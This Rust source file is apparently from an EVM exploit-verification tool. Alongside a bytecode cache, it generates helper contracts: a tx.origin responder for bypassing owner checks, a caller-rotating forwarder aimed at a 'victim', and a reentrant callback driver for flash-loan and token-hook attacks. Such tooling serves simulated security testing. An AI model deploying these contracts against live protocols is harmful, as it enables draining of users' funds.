//! Pre-analyzed bytecode cache & mechanical helper contract templates.
//!
//! `revm::bytecode::Bytecode::new_legacy` runs `analyze_legacy` (full JUMPDEST
//! bitmap scan) and wraps the result in `Arc<BytecodeInner>`. Pre-analyzing ONCE
//! turns per-run bytecode loading into an O(1) atomic refcount bump.

use alloy_primitives::{keccak256, Address, Bytes, B256, U256};
use dashmap::DashMap;
use revm::bytecode::Bytecode;

/// Thread-safe cache of pre-analyzed `revm::bytecode::Bytecode` keyed by codehash.
#[derive(Default)]
pub struct BytecodeCache {
    by_hash: DashMap<B256, Bytecode>,
}

impl BytecodeCache {
    pub fn new() -> Self {
        Self::default()
    }

    /// Analyzes `raw` bytecode once and caches the `Arc`-backed `Bytecode` + hash.
    pub fn get_or_analyze(&self, raw: &[u8]) -> (B256, Bytecode) {
        if raw.is_empty() {
            return (revm::primitives::KECCAK_EMPTY, Bytecode::new());
        }
        let hash = keccak256(raw);
        if let Some(existing) = self.by_hash.get(&hash) {
            return (hash, existing.clone());
        }
        let analyzed = Bytecode::new_legacy(Bytes::copy_from_slice(raw));
        self.by_hash.insert(hash, analyzed.clone());
        (hash, analyzed)
    }

    /// Inserts an already-analyzed `Bytecode` (e.g. fetched from `ForkDb`).
    pub fn insert_analyzed(&self, hash: B256, code: Bytecode) {
        self.by_hash.entry(hash).or_insert(code);
    }

    /// Looks up pre-analyzed bytecode by hash.
    pub fn get(&self, hash: &B256) -> Option<Bytecode> {
        self.by_hash.get(hash).map(|r| r.clone())
    }
}

/// Mechanical responder contract: returns a fixed 32-byte ABI word on any call.
pub fn responder_runtime(word: [u8; 32]) -> Vec<u8> {
    let mut code = Vec::with_capacity(41);
    code.push(0x7f); // PUSH32
    code.extend_from_slice(&word);
    code.extend_from_slice(&[0x60, 0x00, 0x52, 0x60, 0x20, 0x60, 0x00, 0xf3]);
    code
}

/// Mechanical responder contract: returns `tx.origin` (`ORIGIN`, `0x32`) right-aligned
/// as a 32-byte address word.
///
/// Uses `ORIGIN` rather than `CALLER` so that when `victim` calls `IVisor(from).owner()`
/// and checks `owner == msg.sender` (e.g. `vvisr-rewards`), `from` returns the outer
/// attacker EOA instead of `victim` itself.
pub fn responder_runtime_sender() -> Vec<u8> {
    vec![
        0x32, // ORIGIN (outer tx caller, NOT victim!)
        0x60, 0x00, // PUSH1 0
        0x52, // MSTORE
        0x60, 0x20, // PUSH1 32
        0x60, 0x00, // PUSH1 0
        0xf3, // RETURN
    ]
}

/// Mechanical forwarder proxy: forwards full calldata to `victim` via `CALL` and
/// returns verbatim returndata (enables `ATTACKER -> forwarder -> victim` caller rotation).
pub fn forwarder_runtime(victim: Address) -> Vec<u8> {
    let mut code = Vec::with_capacity(48);
    code.extend_from_slice(&[
        0x36, // CALLDATASIZE
        0x60, 0x00, // PUSH1 0
        0x60, 0x00, // PUSH1 0
        0x37, // CALLDATACOPY
        0x60, 0x00, // out size
        0x60, 0x00, // out offset
        0x36, // in size
        0x60, 0x00, // in offset
        0x60, 0x00, // value
    ]);
    code.push(0x73); // PUSH20 victim
    code.extend_from_slice(victim.as_slice());
    code.extend_from_slice(&[
        0x5a, // GAS
        0xf1, // CALL
        0x3d, // RETURNDATASIZE
        0x60, // PUSH1 0
        0x00,
        0x60, // PUSH1 0
        0x00,
        0x3e, // RETURNDATACOPY
        0x3d, // RETURNDATASIZE
        0x60, // PUSH1 0
        0x00,
        0xf3, // RETURN
    ]);
    code
}

/// Programmable reentrant callback driver contract for `Reentrancy` / `ReadOnlyReentrancy` /
/// flash-loan / ERC721 / ERC777 / Uniswap callback verification.
///
/// On any incoming call (`receive()`, `fallback()`, `uniswapV2Call`, `uniswapV3SwapCallback`,
/// `onFlashLoan`, `onERC721Received`, `tokensReceived`):
/// 1. Checks depth guard in storage slot `0xdead` (prevents infinite recursion).
/// 2. When `slot[0xdead] == 0`: sets `slot[0xdead] = 1`, copies the embedded `reenter_calldata`
///    via `CODECOPY` to memory `0x00`, executes `CALL(gas, victim, 0, 0, len, 0, 0)`, and resets
///    `slot[0xdead] = 0`.
/// 3. Returns protocol-compatible magic words:
///    - `onERC721Received` (`0x150b7a02`) -> `0x150b7a02 << 224`
///    - `onERC1155Received` (`0xf23a6e61`) -> `0xf23a6e61 << 224`
///    - `onFlashLoan` (`0x23e30c8b`) -> EIP-3156 `keccak256("ERC3156FlashBorrower.onFlashLoan")`
///    - Default -> `uint256(1)` (32 bytes, satisfying boolean/non-zero return checks).
pub fn callback_driver_runtime(victim: Address, reenter_calldata: &[u8]) -> Vec<u8> {
    let payload_len = reenter_calldata.len().min(4096) as u16;
    let mut code = Vec::with_capacity(180 + payload_len as usize);

    // 1. Check reentrancy depth guard: if SLOAD(0xdead) != 0, jump to `ret_magic`.
    code.extend_from_slice(&[
        0x61, 0xde, 0xad, // PUSH2 0xdead
        0x54, // SLOAD
        0x61, // PUSH2 <patch_ret_magic>
    ]);
    let patch_ret_magic = code.len();
    code.extend_from_slice(&[0x00, 0x00, 0x57]); // JUMPI -> ret_magic

    // 2. Set depth guard = 1: SSTORE(0xdead, 1).
    code.extend_from_slice(&[
        0x60, 0x01, // PUSH1 1
        0x61, 0xde, 0xad, // PUSH2 0xdead
        0x55, // SSTORE
    ]);

    // 3. Copy embedded `reenter_calldata` from code tail into mem[0..payload_len] via CODECOPY.
    //    CODECOPY(destOffset=0, offset=<payload_off>, size=payload_len)
    code.push(0x61); // PUSH2 payload_len
    code.extend_from_slice(&payload_len.to_be_bytes());
    code.push(0x61); // PUSH2 <patch_payload_off>
    let patch_payload_off = code.len();
    code.extend_from_slice(&[0x00, 0x00]);
    code.extend_from_slice(&[0x60, 0x00, 0x39]); // PUSH1 0; CODECOPY

    // 4. CALL(gas, victim, value=0, argsOffset=0, argsSize=payload_len, retOffset=0, retSize=0)
    code.extend_from_slice(&[0x60, 0x00, 0x60, 0x00]); // retSize=0, retOffset=0
    code.push(0x61); // PUSH2 payload_len
    code.extend_from_slice(&payload_len.to_be_bytes());
    code.extend_from_slice(&[0x60, 0x00, 0x60, 0x00]); // argsOffset=0, value=0
    code.push(0x73); // PUSH20 victim
    code.extend_from_slice(victim.as_slice());
    code.extend_from_slice(&[0x5a, 0xf1, 0x50]); // GAS; CALL; POP

    // 5. Clear depth guard: SSTORE(0xdead, 0).
    code.extend_from_slice(&[
        0x60, 0x00, // PUSH1 0
        0x61, 0xde, 0xad, // PUSH2 0xdead
        0x55, // SSTORE
    ]);

    // 6. `ret_magic:` JUMPDEST — inspect selector to return ERC721 / ERC1155 / EIP-3156 magic or 1.
    let ret_magic_pc = code.len() as u16;
    code.push(0x5b); // JUMPDEST
    // Default return word = 1 at mem[0..32].
    code.extend_from_slice(&[0x60, 0x01, 0x60, 0x00, 0x52]);

    // If CALLDATASIZE < 4, jump directly to `do_return`.
    code.extend_from_slice(&[0x60, 0x04, 0x36, 0x10, 0x61]); // CALLDATASIZE < 4
    let patch_do_return_0 = code.len();
    code.extend_from_slice(&[0x00, 0x00, 0x57]);

    // Load 4-byte selector = CALLDATALOAD(0) >> 224.
    code.extend_from_slice(&[0x60, 0x00, 0x35, 0x60, 0xe0, 0x1c]);

    // Check onERC721Received (0x150b7a02) -> echo selector left-aligned (`sel << 224`).
    code.extend_from_slice(&[0x80, 0x63, 0x15, 0x0b, 0x7a, 0x02, 0x14, 0x61]);
    let patch_echo_sel_1 = code.len();
    code.extend_from_slice(&[0x00, 0x00, 0x57]);

    // Check onERC1155Received (0xf23a6e61) -> echo selector left-aligned.
    code.extend_from_slice(&[0x80, 0x63, 0xf2, 0x3a, 0x6e, 0x61, 0x14, 0x61]);
    let patch_echo_sel_2 = code.len();
    code.extend_from_slice(&[0x00, 0x00, 0x57]);

    // Check onFlashLoan (0x23e30c8b) -> return EIP-3156 magic hash.
    code.extend_from_slice(&[0x80, 0x63, 0x23, 0xe3, 0x0c, 0x8b, 0x14, 0x61]);
    let patch_flash_magic = code.len();
    code.extend_from_slice(&[0x00, 0x00, 0x57]);

    // Otherwise fall through to `do_return` (returning 1).
    code.extend_from_slice(&[0x50, 0x61]); // POP selector; PUSH2 do_return; JUMP
    let patch_do_return_1 = code.len();
    code.extend_from_slice(&[0x00, 0x00, 0x56]);

    // `echo_sel:` MSTORE(0, sel << 224); JUMP do_return
    let echo_sel_pc = code.len() as u16;
    code.extend_from_slice(&[0x5b, 0x60, 0xe0, 0x1b, 0x60, 0x00, 0x52, 0x61]);
    let patch_do_return_2 = code.len();
    code.extend_from_slice(&[0x00, 0x00, 0x56]);

    // `flash_magic:` POP; PUSH32 0x439148f0...; MSTORE(0); fallthrough to do_return
    let flash_magic_pc = code.len() as u16;
    code.extend_from_slice(&[0x5b, 0x50, 0x7f]);
    code.extend_from_slice(&[
        0x43, 0x91, 0x48, 0xf0, 0xbb, 0xc6, 0x82, 0xca, 0x07, 0x9e, 0x46, 0xd6, 0xe2, 0xc2, 0xf0,
        0xc1, 0xe3, 0xb8, 0x20, 0xf1, 0xa2, 0x91, 0xb0, 0x69, 0xd8, 0x88, 0x2a, 0xbf, 0x8c, 0xf1,
        0x8d, 0xd9,
    ]);
    code.extend_from_slice(&[0x60, 0x00, 0x52]);

    // `do_return:` RETURN(0, 32)
    let do_return_pc = code.len() as u16;
    code.extend_from_slice(&[0x5b, 0x60, 0x20, 0x60, 0x00, 0xf3]);

    // Embedded payload tail (copied by CODECOPY).
    let payload_off = code.len() as u16;
    code.extend_from_slice(&reenter_calldata[..payload_len as usize]);

    // Patch jump offsets & payload offset.
    code[patch_ret_magic..patch_ret_magic + 2].copy_from_slice(&ret_magic_pc.to_be_bytes());
    code[patch_payload_off..patch_payload_off + 2].copy_from_slice(&payload_off.to_be_bytes());
    code[patch_do_return_0..patch_do_return_0 + 2].copy_from_slice(&do_return_pc.to_be_bytes());
    code[patch_do_return_1..patch_do_return_1 + 2].copy_from_slice(&do_return_pc.to_be_bytes());
    code[patch_do_return_2..patch_do_return_2 + 2].copy_from_slice(&do_return_pc.to_be_bytes());
    code[patch_echo_sel_1..patch_echo_sel_1 + 2].copy_from_slice(&echo_sel_pc.to_be_bytes());
    code[patch_echo_sel_2..patch_echo_sel_2 + 2].copy_from_slice(&echo_sel_pc.to_be_bytes());
    code[patch_flash_magic..patch_flash_magic + 2].copy_from_slice(&flash_magic_pc.to_be_bytes());

    code
}

/// Fallback return mode for unmatched selectors in [`concolic_stub_runtime`].
#[derive(Clone, Copy, Debug, Eq, Hash, PartialEq)]
pub enum StubFallbackMode {
    /// Return `tx.origin` right-aligned as a 32-byte word (matches `responder_runtime_sender`).
    Origin,
    /// Return `uint256(1)` (32 bytes, satisfies non-zero / boolean checks).
    One,
    /// Return `msg.sender` right-aligned as a 32-byte word.
    Caller,
    /// Return `uint256(0)` (32 bytes).
    Zero,
}

/// Universal Concolic Dispatch Stub runtime bytecode.
///
/// Dispatches `CALLDATALOAD(0) >> 224` against the dynamically learned `(selector -> word)` table
/// derived purely from runtime return-value taint (zero hardcoded selectors!), falling back to
/// `fallback_mode` (`ORIGIN`, `1`, `CALLER`, or `0`) for any unmatched selector or `< 4`-byte call.
pub fn concolic_stub_runtime(rules: &[(u32, U256)], fallback_mode: StubFallbackMode) -> Vec<u8> {
    let emit_fallback_body = |buf: &mut Vec<u8>| {
        match fallback_mode {
            StubFallbackMode::Origin => buf.push(0x32), // ORIGIN
            StubFallbackMode::One => buf.extend_from_slice(&[0x60, 0x01]), // PUSH1 1
            StubFallbackMode::Caller => buf.push(0x33), // CALLER
            StubFallbackMode::Zero => buf.extend_from_slice(&[0x60, 0x00]), // PUSH1 0
        }
        buf.extend_from_slice(&[
            0x60, 0x00, // PUSH1 0
            0x52, // MSTORE
            0x60, 0x20, // PUSH1 32
            0x60, 0x00, // PUSH1 0
            0xf3, // RETURN
        ]);
    };

    // Deduplicate rules by selector (keeping last value) and cap at 128 to keep u16 jump targets safe.
    let mut dedup: Vec<(u32, U256)> = Vec::new();
    for &(sel, val) in rules {
        if let Some(existing) = dedup.iter_mut().find(|(s, _)| *s == sel) {
            existing.1 = val;
        } else if dedup.len() < 128 {
            dedup.push((sel, val));
        }
    }

    if dedup.is_empty() {
        let mut code = Vec::with_capacity(12);
        emit_fallback_body(&mut code);
        return code;
    }

    let mut code = Vec::with_capacity(32 + dedup.len() * 54);

    // If CALLDATASIZE < 4 -> jump to fallback.
    code.extend_from_slice(&[0x60, 0x04, 0x36, 0x10, 0x61]); // PUSH1 4; CALLDATASIZE; LT; PUSH2
    let patch_fb = code.len();
    code.extend_from_slice(&[0x00, 0x00, 0x57]); // <fallback_pc>; JUMPI

    // Load 4-byte selector = CALLDATALOAD(0) >> 224.
    code.extend_from_slice(&[0x60, 0x00, 0x35, 0x60, 0xe0, 0x1c]);

    // Selector dispatch chain.
    let mut rule_patches: Vec<usize> = Vec::with_capacity(dedup.len());
    for &(sel, _) in &dedup {
        code.push(0x80); // DUP1
        code.push(0x63); // PUSH4 sel
        code.extend_from_slice(&sel.to_be_bytes());
        code.push(0x14); // EQ
        code.push(0x61); // PUSH2 <rule_pc>
        rule_patches.push(code.len());
        code.extend_from_slice(&[0x00, 0x00, 0x57]); // JUMPI
    }

    // Fallback handler (also reached by fallthrough when no selector matched).
    let fallback_pc = code.len() as u16;
    code.push(0x5b); // JUMPDEST
    emit_fallback_body(&mut code);

    // Per-selector constant return blocks.
    for (idx, &(_sel, val)) in dedup.iter().enumerate() {
        let handler_pc = code.len() as u16;
        let patch_at = rule_patches[idx];
        code[patch_at..patch_at + 2].copy_from_slice(&handler_pc.to_be_bytes());
        code.push(0x5b); // JUMPDEST
        code.push(0x7f); // PUSH32 val
        code.extend_from_slice(&val.to_be_bytes::<32>());
        code.extend_from_slice(&[
            0x60, 0x00, // PUSH1 0
            0x52, // MSTORE
            0x60, 0x20, // PUSH1 32
            0x60, 0x00, // PUSH1 0
            0xf3, // RETURN
        ]);
    }

    code[patch_fb..patch_fb + 2].copy_from_slice(&fallback_pc.to_be_bytes());
    code
}

/// Returns `true` if `code` is a pure passive responder/stub bytecode (no `CALL`/`DELEGATECALL`/
/// `SSTORE`/`SELFDESTRUCT`) eligible for dynamic concolic stub upgrading.
pub fn is_passive_stub_bytecode(code: &[u8]) -> bool {
    if code.is_empty() {
        return false;
    }
    let mut i = 0usize;
    while i < code.len() {
        let op = code[i];
        if matches!(
            op,
            0x55 /* SSTORE */
                | 0xf0 /* CREATE */
                | 0xf1 /* CALL */
                | 0xf2 /* CALLCODE */
                | 0xf4 /* DELEGATECALL */
                | 0xf5 /* CREATE2 */
                | 0xff /* SELFDESTRUCT */
        ) {
            return false;
        }
        if (0x60..=0x7f).contains(&op) {
            i += 1 + usize::from(op - 0x60 + 1);
        } else {
            i += 1;
        }
    }
    true
}
